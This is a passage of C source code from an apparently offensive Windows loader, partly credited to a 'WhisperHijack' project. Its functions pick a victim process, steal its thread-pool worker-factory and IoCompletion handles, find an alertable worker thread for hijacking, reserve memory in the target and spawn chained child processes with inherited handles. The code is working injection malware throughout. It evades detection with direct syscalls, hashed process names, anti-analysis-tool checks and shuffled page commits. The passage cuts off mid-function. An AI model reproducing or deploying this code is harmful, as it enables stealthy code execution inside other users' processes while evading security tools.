//   (f) has at least one TP_IO, TP_ALPC, or TP_JOB inside that pool
//   (g) exposes an IoCompletion handle we can duplicate (so we can fire the Callback)
//   (h) has at least one WrQueue thread whose Win32StartAddress matches the factory's StartRoutine (ntdll!TppWorkerThread)
//
// The first candidate that passes every gate wins. With WL_SANDBOX_CHECKS on, a running process whose image
// name is in the analysis-tool list (WL_TOOL_HASHES) aborts the scan.
//
static BOOL FindTpInjectTargetProcess(VOID)
{
    BOOL                            bResult             = FALSE;
    NTSTATUS                        ntStatus            = STATUS_SUCCESS;
    PSYSTEM_PROCESS_INFORMATION     pSystemProcInfo     = NULL;
    PSYSTEM_HANDLE_INFORMATION_EX   pHandleCache        = NULL;
    DWORD                           dwCurrentProcessId  = NtCurrentProcessId();
    PSYSTEM_PROCESS_INFORMATION     pCurrentProcInfo    = NULL;
    USHORT                          usWorkerFactoryType   = (USHORT)ObTypeIndexTpWorkerFactory;
    USHORT                          usIoCompletionType    = (USHORT)ObTypeIndexIoCompletion;
#if WL_DEBUG && WL_TARGET_COUNT
    ULONG                           uPinnedCandidates      = 0;
#endif


    // Fresh scan: wipe any leftover state in the global before populating it.
    memset(&g_tpInjectTarget, 0, sizeof(g_tpInjectTarget));

    if (!RunNtQuerySystemInformation((PVOID*)&pSystemProcInfo, SystemProcessInformation))
    {
        DBG("[!] RunNtQuerySystemInformation [SystemProcessInformation] Failed");
        goto _END_OF_FUNC;
    }

    if (!RunNtQuerySystemInformation((PVOID*)&pHandleCache, SystemExtendedHandleInformation))
    {
        DBG("[!] RunNtQuerySystemInformation [SystemExtendedHandleInformation] Failed");
        goto _END_OF_FUNC;
    }

    // The handle-table object type indexes are build-specific: read them off our own objects instead of trusting the defaults
    if (WlQueryTypeIndexes(&usWorkerFactoryType, &usIoCompletionType))
    {
        DBG("[i] Object Type Indexes: TpWorkerFactory=0x%X, IoCompletion=0x%X (resolved at runtime)", usWorkerFactoryType, usIoCompletionType);
    }
    else
    {
        DBG("[i] Object Type Indexes: TpWorkerFactory=0x%X, IoCompletion=0x%X (build-specific defaults)", usWorkerFactoryType, usIoCompletionType);
    }

    pCurrentProcInfo = pSystemProcInfo;

    while (TRUE)
    {
        HANDLE              hCandidateProcess       = NULL,
                            hCandidateThreadHandle  = NULL,
                            hCandidateThreadId      = NULL,
                            hStolenWorkerFactory    = NULL,
                            hStolenIoCompletion     = NULL;
        DWORD               dwCurrentPid            = (DWORD)(ULONG_PTR)pCurrentProcInfo->UniqueProcessId;
        PWSTR               pwszBase                = NULL;
        WCHAR               wzBase[MAX_PATH]        = { 0 };
        UINT32              uNameHash               = 0;
        BOOL                bHasParkedWorker        = FALSE;
        OBJECT_ATTRIBUTES   ObjAttr                 = { 0 };
        CLIENT_ID           ClientId                = { 0 };
        ULONG_PTR           ullWow64PebAddress      = 0x00;
        ULONG               uReturnedLength         = 0x00;
        PVOID               pTpPoolVA               = NULL;
        DWORD               dwFactoryPid            = 0x00;
        PVOID               pFactoryStartRoutine    = NULL;
        ULONG_PTR           ulFactoryIdx          = 0x00,         // snapshot cursors: StealHandleOfIndexType moves one past each handle it hands out
                            ulIoCompletionIdx     = 0x00;

#define MAX_PARKED_TIDS_PER_PROCESS 64
        HANDLE              hParkedTids[MAX_PARKED_TIDS_PER_PROCESS]    = { 0 };
#undef MAX_PARKED_TIDS_PER_PROCESS
        ULONG               uParkedTidCount                             = 0x00;

        // Skip System Idle (0), System (4), and ourselves.
        if (dwCurrentPid <= 0x04 || dwCurrentPid == dwCurrentProcessId)
            goto _NEXT_PROCESS;

        // Selection rules (--target / --exclude). The base image name is hashed (CRC32b,
        // case-insensitive, seeded) and compared against the generated lists, so no target name is stored.
        // The base name is copied out of the counted ImageName, which may be a whole path
        if (!(pwszBase = WlImageBaseName(&pCurrentProcInfo->ImageName, wzBase, ARRAYSIZE(wzBase))))
            goto _NEXT_PROCESS;

        uNameHash = HashIStringW(pwszBase);

        // The analysis-tool rule comes first: the --target / --exclude filters must not skip it
        if (WL_SANDBOX_CHECKS && WlHashInList(WL_TOOL_HASHES, WL_TOOL_HASH_COUNT, uNameHash))
        {
            DBG("[!] Analysis Tool Present: %ls", pwszBase);
            goto _END_OF_FUNC;
        }

        if (WL_TARGET_COUNT && !WlHashInList(WL_TARGET_HASHES, WL_TARGET_COUNT, uNameHash))
            goto _NEXT_PROCESS;

#if WL_DEBUG && WL_TARGET_COUNT
        uPinnedCandidates++;
#endif

        if (WL_EXCLUDE_COUNT && WlHashInList(WL_EXCLUDE_HASHES, WL_EXCLUDE_COUNT, uNameHash))
            goto _NEXT_PROCESS;

        // --interactive rule 1: only processes of the loader's own logon session
        if (WL_INTERACTIVE && pCurrentProcInfo->SessionId != NtCurrentPeb()->SessionId)
            goto _NEXT_PROCESS;

        // Collect every WrQueue-parked TID in this process. We can't tell a Win32 TPP
        // worker from a non-TPP KQUEUE waiter at snapshot time (see the comment on IsThreadTppWorker),
        // so collect all candidates and filter per-thread later. Cap is generous;
        // truncation is logged but nearly impossible in practice.
        for (ULONG uThreadIdx = 0; uThreadIdx < pCurrentProcInfo->NumberOfThreads; uThreadIdx++)
        {
            PSYSTEM_THREAD_INFORMATION pThreadInfo = &pCurrentProcInfo->ThreadInfos[uThreadIdx];

            if (pThreadInfo->ThreadState == Waiting && pThreadInfo->WaitReason == WrQueue)
            {
                if (uParkedTidCount >= ARRAYSIZE(hParkedTids))
                {
                    DBG("[!] WrQueue Thread Cap Hit In %ls (PID:%lu); Truncating At %lu", pwszBase, dwCurrentPid, uParkedTidCount);
                    break;
                }
                hParkedTids[uParkedTidCount++] = pThreadInfo->ClientId.UniqueThread;
                bHasParkedWorker               = TRUE;
            }
        }

        if (!bHasParkedWorker)
        {
#if WL_DEBUG && WL_TARGET_COUNT
            DBG("[-] %ls (PID:%lu) Dropped: No WrQueue-Parked Thread", pwszBase, dwCurrentPid);
#endif
            goto _NEXT_PROCESS;
        }

        // OBJ_INHERIT on every handle we open here so they chain through
        // PS_ATTRIBUTE_HANDLE_LIST down to the Writer, and from there to the
        // Flipper, without re-duplication.
        InitializeObjectAttributes(&ObjAttr, NULL, OBJ_INHERIT, NULL, NULL);
        ClientId.UniqueProcess = pCurrentProcInfo->UniqueProcessId;
        ClientId.UniqueThread  = NULL;

        INITIALIZE_SYSCALL(g_Syscalls.ntOpenProcess);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hCandidateProcess,
            PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | PROCESS_DUP_HANDLE,
            &ObjAttr, &ClientId);
        if (!NT_SUCCESS(ntStatus) || !hCandidateProcess)
        {
            // Access denied is the usual outcome for a process we may not open; it is still why this candidate was dropped
            DBG("%s %ls (PID:%lu) Dropped: NtOpenProcess Failed With Error: 0x%.8X", ntStatus == STATUS_ACCESS_DENIED ? "[-]" : "[!]",
                pwszBase, dwCurrentPid, (UINT)(ntStatus));
            goto _NEXT_PROCESS;
        }

#if WL_INTERACTIVE
        // --interactive rule 2: outside any app container, and at exactly medium integrity
        if (!WlCanShowUi(hCandidateProcess))
        {
            DBG("[-] %ls (PID:%lu) Dropped: Not A Medium-Integrity Desktop Process (App Container, Or Another Integrity Level)",
                pwszBase, dwCurrentPid);
            goto _CLOSE_PROC_AND_CONTINUE;
        }
#endif

        // Reject WoW64 processes; our x64 payload and the x64 TP_POOL layout both assume a native 64-bit target.
        INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationProcess);
        ntStatus = (NTSTATUS)INVOKE_SYSCALL(hCandidateProcess, (ULONG_PTR)ProcessWow64Information, &ullWow64PebAddress, (ULONG_PTR)sizeof(ULONG_PTR), &uReturnedLength);
        if (!NT_SUCCESS(ntStatus) || ullWow64PebAddress != 0x00)
        {
            DBG("[-] %ls (PID:%lu) Dropped: Not A Native 64-bit Process (0x%.8X)", pwszBase, dwCurrentPid, (UINT)(ntStatus));
            goto _CLOSE_PROC_AND_CONTINUE;
        }

        // Steal a TpWorkerFactory handle so we can fetch the TP_POOL VA. A snapshot entry can be stale by now and
        // duplicate an object of another type: that handle fails the query, and the next one is tried.
        while (TRUE)
        {
            if (!(hStolenWorkerFactory = StealHandleOfIndexType(pHandleCache, hCandidateProcess, dwCurrentPid, usWorkerFactoryType, &ulFactoryIdx)))
            {
                DBG("[!] No Usable TpWorkerFactory Handle Left For %ls (PID:%lu)", pwszBase, dwCurrentPid);
                goto _CLOSE_PROC_AND_CONTINUE;
            }

            if (QueryWorkerFactoryStartParameter(hStolenWorkerFactory, &pTpPoolVA, &dwFactoryPid, &pFactoryStartRoutine) &&
                dwFactoryPid == dwCurrentPid && pFactoryStartRoutine)
                break;

            DBG("[-] %ls (PID:%lu): WorkerFactory Handle 0x%p Not Usable, Trying The Next One", pwszBase, dwCurrentPid, hStolenWorkerFactory);

            INITIALIZE_SYSCALL(g_Syscalls.ntClose);
            (VOID)INVOKE_SYSCALL(hStolenWorkerFactory);
            hStolenWorkerFactory = NULL;
        }

        // Factory served its purpose; close it before walking the pool.
        INITIALIZE_SYSCALL(g_Syscalls.ntClose);
        (VOID)INVOKE_SYSCALL(hStolenWorkerFactory);
        hStolenWorkerFactory = NULL;

        // Walk the target's TP_POOL.PoolObjectList looking for a usable
        // TP_IO / TP_ALPC / TP_JOB. On success this writes the pool-object
        // fields into g_tpInjectTarget; the next iteration overwrites them.
        if (!FindPoolObjectInTargetPool(hCandidateProcess, pTpPoolVA))
        {
            DBG("[-] %ls (PID:%lu) Dropped: No TP_IO / TP_ALPC / TP_JOB In Its Pool", pwszBase, dwCurrentPid);
            goto _CLOSE_PROC_AND_CONTINUE;
        }

        // Need an IoCompletion handle to fire the completion packet in the Flipper.
        if (!(hStolenIoCompletion = StealHandleOfIndexType(pHandleCache, hCandidateProcess, dwCurrentPid, usIoCompletionType, &ulIoCompletionIdx)))
        {
            DBG("[!] StealHandleOfIndexType Found No Duplicatable IoCompletion Handle For %ls (PID:%lu)", pwszBase, dwCurrentPid);
            goto _CLOSE_PROC_AND_CONTINUE;
        }

        //
        // Walk every WrQueue TID we collected, opening each in turn, and
        // keep the first whose Win32StartAddress equals pFactoryStartRoutine
        // (ntdll!TppWorkerThread). This filters out .NET pollers and any
        // other non-TPP WrQueue dwellers so we only hand the APC chain to a
        // thread whose kernel wait is actually alertable (check the comment on IsThreadTppWorker).
        //
        {
            ULONG uTidIdx       = 0x00;
            PVOID pActualStart  = NULL;

            for (uTidIdx = 0; uTidIdx < uParkedTidCount; uTidIdx++)
            {
                InitializeObjectAttributes(&ObjAttr, NULL, OBJ_INHERIT, NULL, NULL);
                ClientId.UniqueProcess = pCurrentProcInfo->UniqueProcessId;    // a TID reused by another process must not open
                ClientId.UniqueThread  = hParkedTids[uTidIdx];

                INITIALIZE_SYSCALL(g_Syscalls.ntOpenThread);
                ntStatus = (NTSTATUS)INVOKE_SYSCALL(&hCandidateThreadHandle, THREAD_ALL_ACCESS, &ObjAttr, &ClientId);
                if (!NT_SUCCESS(ntStatus) || !hCandidateThreadHandle)
                {
                    DBG("[!] NtOpenThread Failed For %ls (TID:%lu) With Error: 0x%.8X",
                        pwszBase, (DWORD)(ULONG_PTR)hParkedTids[uTidIdx], (UINT)(ntStatus));
                    hCandidateThreadHandle = NULL;
                    continue;
                }

                pActualStart = NULL;
                if (IsThreadTppWorker(hCandidateThreadHandle, pFactoryStartRoutine, &pActualStart))
                {
                    hCandidateThreadId = hParkedTids[uTidIdx];
                    DBG("[+] TPP Worker Confirmed: %ls (TID:%lu, Win32StartAddress=0x%p == StartRoutine)",
                        pwszBase, (DWORD)(ULONG_PTR)hCandidateThreadId, pActualStart);
                    break;
                }

                DBG("[-] Non-TPP WrQueue Thread Rejected: %ls (TID:%lu, Win32StartAddress=0x%p != StartRoutine 0x%p)",
                    pwszBase, (DWORD)(ULONG_PTR)hParkedTids[uTidIdx], pActualStart, pFactoryStartRoutine);

                INITIALIZE_SYSCALL(g_Syscalls.ntClose);
                (VOID)INVOKE_SYSCALL(hCandidateThreadHandle);
                hCandidateThreadHandle = NULL;
            }

            if (!hCandidateThreadHandle)
            {
                // None of the WrQueue threads is a genuine TPP worker. Drop the stolen IoCompletion and move on.
                DBG("[-] No Genuine TPP Worker Among %lu WrQueue Thread(s) In %ls (PID:%lu) - Skipping",
                    uParkedTidCount, pwszBase, dwCurrentPid);

                INITIALIZE_SYSCALL(g_Syscalls.ntClose);
                (VOID)INVOKE_SYSCALL(hStolenIoCompletion);
                hStolenIoCompletion = NULL;

                goto _CLOSE_PROC_AND_CONTINUE;
            }
        }

        //
        // Current process candidate has passed every requirement: accept it. The base name is kept
        // because the context-keyed payload key (WL_CONTEXT_KEYED) is derived from it.
        //
        g_tpInjectTarget.dwProcessId     = dwCurrentPid;
        g_tpInjectTarget.dwThreadId      = (DWORD)(ULONG_PTR)hCandidateThreadId;
        g_tpInjectTarget.hProcess        = hCandidateProcess;
        g_tpInjectTarget.hThread         = hCandidateThreadHandle;
        g_tpInjectTarget.hIoCompletion   = hStolenIoCompletion;
        {
            SIZE_T cchName = wcslen(pwszBase);

            if (cchName > MAX_PATH - 1) cchName = MAX_PATH - 1;
            memcpy(g_tpInjectTarget.wszProcessName, pwszBase, cchName * sizeof(WCHAR));
        }

        DBG("[+] Target Accepted: %ls (PID:%lu, TID:%lu, Kind=%s)",
            pwszBase, dwCurrentPid, (DWORD)(ULONG_PTR)hCandidateThreadId,
            (g_tpInjectTarget.TpObjectFound == TpObjectKindIo)   ? "TP_IO"   :
            (g_tpInjectTarget.TpObjectFound == TpObjectKindAlpc) ? "TP_ALPC" : "TP_JOB");
        DBG("[+]   hProcess=0x%p hThread=0x%p hIoCompletion=0x%p",
            g_tpInjectTarget.hProcess, g_tpInjectTarget.hThread, g_tpInjectTarget.hIoCompletion);
        DBG("[+]   OuterBase=0x%p &TP_DIRECT=0x%p &TP_DIRECT.Callback=0x%p OriginalCallback=0x%p",
            g_tpInjectTarget.pOuterBase, g_tpInjectTarget.pTpDirectVA,
            g_tpInjectTarget.pTpDirectCallbackVA, g_tpInjectTarget.pOriginalCallback);

        bResult = TRUE;
        goto _END_OF_FUNC;

_CLOSE_PROC_AND_CONTINUE:
        if (hCandidateProcess)
        {
            INITIALIZE_SYSCALL(g_Syscalls.ntClose);
            (VOID)INVOKE_SYSCALL(hCandidateProcess);
        }
_NEXT_PROCESS:
        if (pCurrentProcInfo->NextEntryOffset == 0x00)
            break;
        pCurrentProcInfo = (PSYSTEM_PROCESS_INFORMATION)((ULONG_PTR)pCurrentProcInfo + pCurrentProcInfo->NextEntryOffset);
    }

    if (!bResult)
    {
        DBG("[!] FindTpInjectTargetProcess: Scanned Every Process, No Candidate Met Criteria");
#if WL_DEBUG && WL_TARGET_COUNT
        DBG("[!] Pinned Target: %lu Running Process(es) Carried The Name - %s", uPinnedCandidates,
            uPinnedCandidates ? "each was reached by the scan and dropped for a reason logged above" : "it is not running");
#endif
    }

_END_OF_FUNC:
    if (pSystemProcInfo) WlFreeLocal(pSystemProcInfo, 0);
    if (pHandleCache)    WlFreeLocal(pHandleCache, 0);
    return bResult;
}

#pragma endregion   // Target Discovery

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// The following functions are from
// https://github.com/Maldev-Academy/WhisperHijack

#pragma region Granularity-Based Allocation

//
// Walk the generated list of candidate base addresses (WL_ALLOC_CANDIDATES) and return the first one whose
// span of granularity-sized chunks is entirely MEM_FREE in the target.
//
static PVOID FindSuitableAddress(IN HANDLE hProcess, IN ULONG uLength, IN ULONG uGranularity, OUT PULONG puGranularityCount OPTIONAL)
{
    MEMORY_BASIC_INFORMATION    MbiRegion           = { 0 };
    ULONG_PTR                   uAddress            = 0x00;
    ULONG                       uGranularityCount   = 0x00;
    ULONG                       uFreeCount          = 0x00;
    NTSTATUS                    ntStatus            = STATUS_SUCCESS;
    SIZE_T                      sReturnLength       = 0x00;

    // Calculate how many granularity-sized chunks are needed to cover uLength
    uGranularityCount = (uLength / uGranularity) + 1;

    if (puGranularityCount) *puGranularityCount = uGranularityCount;

    DBG("[i] Searching For %lu Bytes (%lu Chunks Of 0x%lX) In Handle 0x%p", uLength, uGranularityCount, uGranularity, hProcess);

    for (ULONG ulIdx = 0; ulIdx < WL_ALLOC_CANDIDATE_COUNT; ulIdx++)
    {
        uFreeCount = 0;

        // Walk each granularity-sized chunk forward from the candidate base
        for (ULONG uChunk = 0; uChunk < uGranularityCount; uChunk++)
        {
            // Derive the address for this chunk cleanly from the base each iteration
            uAddress = (ULONG_PTR)WL_ALLOC_CANDIDATES[ulIdx] + ((ULONG_PTR)uChunk * uGranularity);

            memset(&MbiRegion, 0, sizeof(MbiRegion));

            // Run NtQueryVirtualMemory(MemoryBasicInformation)
            INITIALIZE_SYSCALL(g_Syscalls.ntQueryVirtualMemory);
            ntStatus = (NTSTATUS)INVOKE_SYSCALL(hProcess, (PVOID)uAddress, MemoryBasicInformation, &MbiRegion, sizeof(MbiRegion), &sReturnLength);

            // Any failure (invalid address past user-mode, unmapped, etc.) disqualifies the candidate
            if (!NT_SUCCESS(ntStatus))
                break;

            // Candidate is unsuitable if any chunk in range is not free, or the free hole ends before the chunk does
            if (MbiRegion.State != MEM_FREE ||
                (ULONG_PTR)MbiRegion.BaseAddress + MbiRegion.RegionSize < uAddress + uGranularity)
                break;

            uFreeCount++;
        }

        // All chunks were free.
        if (uFreeCount == uGranularityCount)
        {
            DBG("[+] Found Suitable Address: 0x%p (%lu Chunks Free)", (PVOID)WL_ALLOC_CANDIDATES[ulIdx], uFreeCount);
            return (PVOID)WL_ALLOC_CANDIDATES[ulIdx];
        }
    }

    DBG("[-] No Suitable Address Found Across %lu Candidates", (ULONG)WL_ALLOC_CANDIDATE_COUNT);
    return NULL;
}

//
// Take back what AllocateVirtualMemory reserved for uLength bytes at pBaseAddress: one MEM_RELEASE per
// granularity region. Each was reserved on its own, except when the kernel placed them: then one reservation
// covers them all and the first release takes it. The committed pages go with them, plaintext included.
//
static VOID FreeVirtualMemory(IN HANDLE hProcess, IN PVOID pBaseAddress, IN ULONG uLength)
{
    WL_SYSTEM_BASIC_INFORMATION     BasicInfo           = { 0 };

    if (!hProcess || !pBaseAddress || !uLength || !WlQueryBasicInfo(&BasicInfo))
        return;

    for (ULONG ulIdx = 0; ulIdx <= uLength / BasicInfo.AllocationGranularity; ulIdx++)
    {
        PVOID   pRegion = (PVOID)((ULONG_PTR)pBaseAddress + (ULONG_PTR)ulIdx * BasicInfo.AllocationGranularity);
        SIZE_T  cbFree  = 0;

        INITIALIZE_SYSCALL(g_Syscalls.ntFreeVirtualMemory);
        (VOID)INVOKE_SYSCALL(hProcess, &pRegion, &cbFree, (ULONG_PTR)MEM_RELEASE);
    }
}

//
// Reserve each granularity-sized region at the base returned by FindSuitableAddress
// as PAGE_NOACCESS, then commit each page inside it individually with the requested
// protection. Granularity-based allocation keeps the payload region at a predictable
// address and lets us shape the commit pattern per page (sequential, or shuffled when
// WL_PAGE_ORDER_RANDOM is on). When every candidate address is taken already, the kernel
// places the regions instead, in one reservation.
//
static PVOID AllocateVirtualMemory(IN HANDLE hProcess, IN ULONG uLength, IN ULONG uProtection)
{
    PVOID                           pBaseAddress        = NULL;
    PVOID                           pTmpAddress         = NULL;
    SIZE_T                          sTmpSize            = 0x00;
    ULONG_PTR                       uGranularityAlloc   = 0x00,
                                   uPageAddress        = 0x00;
    ULONG                           uGranularityCount   = 0x00,
                                   uPages              = 0x00;
    ULONG                           uOrder[256]         = { 0 };
    WL_SYSTEM_BASIC_INFORMATION     BasicInfo           = { 0 };
    NTSTATUS                        ntStatus            = STATUS_SUCCESS;
    BOOL                            bKernelChosen       = FALSE;

    if (!hProcess || !uLength || !uProtection)
        return NULL;

    if (!WlQueryBasicInfo(&BasicInfo))
    {
        DBG("[!] WlQueryBasicInfo Failed");
        return NULL;
    }

    // Commit order of the pages inside every region: identity, or a per-run Fisher-Yates shuffle
    uPages = BasicInfo.AllocationGranularity / BasicInfo.PageSize;
    if (uPages > ARRAYSIZE(uOrder)) uPages = ARRAYSIZE(uOrder);
    for (ULONG ulIdx = 0; ulIdx < uPages; ulIdx++) uOrder[ulIdx] = ulIdx;

#if WL_PAGE_ORDER_RANDOM
    for (ULONG ulIdx = uPages - 1; ulIdx > 0; ulIdx--)
    {
        ULONG uSwap   = WlRand32() % (ulIdx + 1);
        ULONG uTmp    = uOrder[ulIdx];

        uOrder[ulIdx] = uOrder[uSwap];
        uOrder[uSwap] = uTmp;
    }
#endif

    // Find a suitable base address among the candidates, receiving the granularity count to avoid recomputing it
    pBaseAddress  = FindSuitableAddress(hProcess, uLength, BasicInfo.AllocationGranularity, &uGranularityCount);
    bKernelChosen = pBaseAddress ? FALSE : TRUE;

    if (bKernelChosen)
    {
        // Every candidate is taken: a target that received the payload once per candidate keeps every region.
        // The kernel then places the regions, in one reservation; the commit pattern below stays as it is.
        DBG("[i] All %lu Candidate Addresses Are Taken In The Target: The Kernel Places The Region", (ULONG)WL_ALLOC_CANDIDATE_COUNT);
    }

    uGranularityAlloc = (ULONG_PTR)pBaseAddress;

    // Reserve each granularity-sized region, then commit its individual pages
    for (ULONG ulIdx = 0; ulIdx < uGranularityCount; ulIdx++)
    {
        // One reservation covers every region when the kernel placed them; otherwise each region is reserved on its own
        if (!bKernelChosen || ulIdx == 0)
        {
            // Reserve as PAGE_NOACCESS: one granularity-sized region, or all of them at once
            pTmpAddress = (PVOID)uGranularityAlloc;                  // NULL asks for the kernel's choice
            sTmpSize    = (SIZE_T)BasicInfo.AllocationGranularity * (bKernelChosen ? uGranularityCount : 1);

            // Run NtAllocateVirtualMemory
            INITIALIZE_SYSCALL(g_Syscalls.ntAllocateVirtualMemory);
            ntStatus = (NTSTATUS)INVOKE_SYSCALL(hProcess, &pTmpAddress, 0, &sTmpSize, MEM_RESERVE, PAGE_NOACCESS);
            if (!NT_SUCCESS(ntStatus))
            {
                DBG("[!] NtAllocateVirtualMemory Failed With Error: 0x%.8X", (UINT)(ntStatus));
                // Only the regions reserved so far are ours: the target may have taken this one since the query
                FreeVirtualMemory(hProcess, pBaseAddress, ulIdx ? (ulIdx - 1) * BasicInfo.AllocationGranularity + 1 : 0);
                return NULL;
            }

            if (bKernelChosen)
                uGranularityAlloc = (ULONG_PTR)(pBaseAddress = pTmpAddress);
        }

        DBG("[+] Reserved Granularity Region %lu/%lu: 0x%p", ulIdx + 1, uGranularityCount, (PVOID)uGranularityAlloc);

        // Commit each page within the reserved region with the requested protection
        for (ULONG uPage = 0; uPage < uPages; uPage++)
        {
            uPageAddress = uGranularityAlloc + ((ULONG_PTR)uOrder[uPage] * BasicInfo.PageSize);
            pTmpAddress  = (PVOID)uPageAddress;
            sTmpSize     = (SIZE_T)BasicInfo.PageSize;

            // Run NtAllocateVirtualMemory
            INITIALIZE_SYSCALL(g_Syscalls.ntAllocateVirtualMemory);
            ntStatus = (NTSTATUS)INVOKE_SYSCALL(hProcess, &pTmpAddress, 0, &sTmpSize, MEM_COMMIT, uProtection);
            if (!NT_SUCCESS(ntStatus))
            {
                DBG("[!] NtAllocateVirtualMemory Failed With Error: 0x%.8X", (UINT)(ntStatus));
                FreeVirtualMemory(hProcess, pBaseAddress, ulIdx * BasicInfo.AllocationGranularity + 1);
                return NULL;
            }
        }

        DBG("[i] Committed %lu Pages (%s Order)", uPages, WL_PAGE_ORDER_RANDOM ? "Shuffled" : "Sequential");

        uGranularityAlloc += BasicInfo.AllocationGranularity;
    }

    DBG("[+] Allocated %lu Bytes @ 0x%p (%lu Regions Committed)", uLength, pBaseAddress, uGranularityCount);
    return pBaseAddress;
}

#pragma endregion   // Granularity-Based Allocation

// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
// The following function is from
// https://github.com/Maldev-Academy/WhisperHijack

#pragma region Process Creation

//
// Spawn a child via NtCreateUserProcess with the WL_CHILD_MITIGATION mitigation
// attribute and an optional PS_ATTRIBUTE_HANDLE_LIST for cross-process handle inheritance. Both the
// Grandparent to Writer and Writer to Flipper hops go through this function.
//
static BOOL SpawnChildProcess(IN LPCWSTR pwszImagePath, IN LPCWSTR pwszCommandLine, IN BOOL bHardenChild, IN OPTIONAL PHANDLE pInheritHandles, IN ULONG uInheritHandleCount)
{
    NTSTATUS                            ntStatus                = STATUS_SUCCESS;
    PRTL_USER_PROCESS_PARAMETERS        pProcParams             = NULL;
    PPS_ATTRIBUTE_LIST                  pAttrList               = NULL;
    SIZE_T                              sAttrListSize           = 0x00;
    ULONG                               uAttrCount              = 0x00,
                                        uAttrIndex              = 0x00;
    UINT64                              u64MitigationPolicy     = WL_CHILD_MITIGATION;
    UNICODE_STRING                      usImagePath             = { 0 };
    UNICODE_STRING                      usCommandLine           = { 0 };
    UNICODE_STRING                      usCurrentDir            = { 0 };
    PS_CREATE_INFO                      psCreateInfo            = { 0 };
    WL_ALIGN(8) UCHAR          AttrListBuf[sizeof(SIZE_T) + 3 * sizeof(PS_ATTRIBUTE)] = { 0 };
    HANDLE                              hChildProcess           = NULL;
    HANDLE                              hChildThread            = NULL;
    BOOL                                bResult                 = FALSE;

    if (!pwszImagePath || !pwszCommandLine)
        return FALSE;

    // Build UNICODE_STRINGs for the three required path strings 
    WlInitUnicodeString(&usImagePath,   pwszImagePath);
    WlInitUnicodeString(&usCommandLine, pwszCommandLine);
    WlInitUnicodeString(&usCurrentDir,  L"C:\\Windows\\System32\\");

    // Build RTL_USER_PROCESS_PARAMETERS  
    ntStatus = g_WinAPIs.pRtlCreateProcessParametersEx(
        &pProcParams,
        &usImagePath,
        NULL,                                   // DllPath           (Default)
        &usCurrentDir,                          // CurrentDirectory   
        &usCommandLine,                         // CommandLine       
        NULL,                                   // Environment       (Inherit)
        NULL,                                   // WindowTitle
        NULL,                                   // DesktopInfo
        NULL,                                   // ShellInfo
        NULL,                                   // RuntimeData
        RTL_USER_PROC_PARAMS_NORMALIZED
    );

    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] RtlCreateProcessParametersEx Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    // Build PS_ATTRIBUTE_LIST(s) 
    //
    // Required: PsAttributeImageName
    // Optional: PsAttributeMitigationOptions  (if bHardenChild)
    // Optional: PsAttributeHandleList         (if uInheritHandleCount > 0)
    //
    uAttrCount      = 1 + (bHardenChild ? 1 : 0) + (uInheritHandleCount > 0 ? 1 : 0);
    sAttrListSize   = sizeof(SIZE_T) + (uAttrCount * sizeof(PS_ATTRIBUTE));

    // At most three attributes: the list lives on the stack, no heap involved
    pAttrList                   = (PPS_ATTRIBUTE_LIST)AttrListBuf;
    pAttrList->TotalLength      = sAttrListSize;

    // Attribute: Image name (always present)
    pAttrList->Attributes[uAttrIndex].Attribute = PS_ATTRIBUTE_IMAGE_NAME;
    pAttrList->Attributes[uAttrIndex].Size      = usImagePath.Length;
    pAttrList->Attributes[uAttrIndex].ValuePtr  = usImagePath.Buffer;
    uAttrIndex++;

    // Attribute: Mitigation policy (only when hardening was requested)
    if (bHardenChild)
    {
        pAttrList->Attributes[uAttrIndex].Attribute = PS_ATTRIBUTE_MITIGATION_OPTIONS;
        pAttrList->Attributes[uAttrIndex].Size      = sizeof(u64MitigationPolicy);
        pAttrList->Attributes[uAttrIndex].ValuePtr  = &u64MitigationPolicy;
        uAttrIndex++;
    }

    // Attribute: Inherit handle list (only when handles were supplied)
    if (uInheritHandleCount > 0)
    {
        pAttrList->Attributes[uAttrIndex].Attribute = PS_ATTRIBUTE_HANDLE_LIST;
        pAttrList->Attributes[uAttrIndex].Size      = uInheritHandleCount * sizeof(HANDLE);
        pAttrList->Attributes[uAttrIndex].ValuePtr  = pInheritHandles;
        uAttrIndex++;
    }

    // Build PS_CREATE_INFO 
    psCreateInfo.Size   = sizeof(PS_CREATE_INFO);
    psCreateInfo.State  = PsCreateInitialState;

    // Run NtCreateUserProcess 
    INITIALIZE_SYSCALL(g_Syscalls.ntCreateUserProcess);
    ntStatus = (NTSTATUS)INVOKE_SYSCALL(
        &hChildProcess,                                                         // ProcessHandle
        &hChildThread,                                                          // ThreadHandle
        PROCESS_ALL_ACCESS,                                                     // ProcessDesiredAccess
        THREAD_ALL_ACCESS,                                                      // ThreadDesiredAccess
        NULL,                                                                   // ProcessObjectAttributes
        NULL,                                                                   // ThreadObjectAttributes
        (uInheritHandleCount > 0) ? PROCESS_CREATE_FLAGS_INHERIT_HANDLES : 0,   // ProcessFlags
        (ULONG_PTR)0,                                                           // ThreadFlags
        pProcParams,                                                            // ProcessParameters
        &psCreateInfo,                                                          // CreateInfo
        pAttrList                                                               // AttributeList
    );
    if (!NT_SUCCESS(ntStatus))
    {
        DBG("[!] NtCreateUserProcess Failed With Error: 0x%.8X", (UINT)(ntStatus));
        goto _END_OF_FUNC;
    }

    DBG("[+] %s Child Spawned (hProcess=0x%p, hThread=0x%p)", bHardenChild ? "Hardened" : "Normal", hChildProcess, hChildThread);
    
    bResult = TRUE;

_END_OF_FUNC:
    if (pProcParams)        g_WinAPIs.pRtlDestroyProcessParameters(pProcParams);

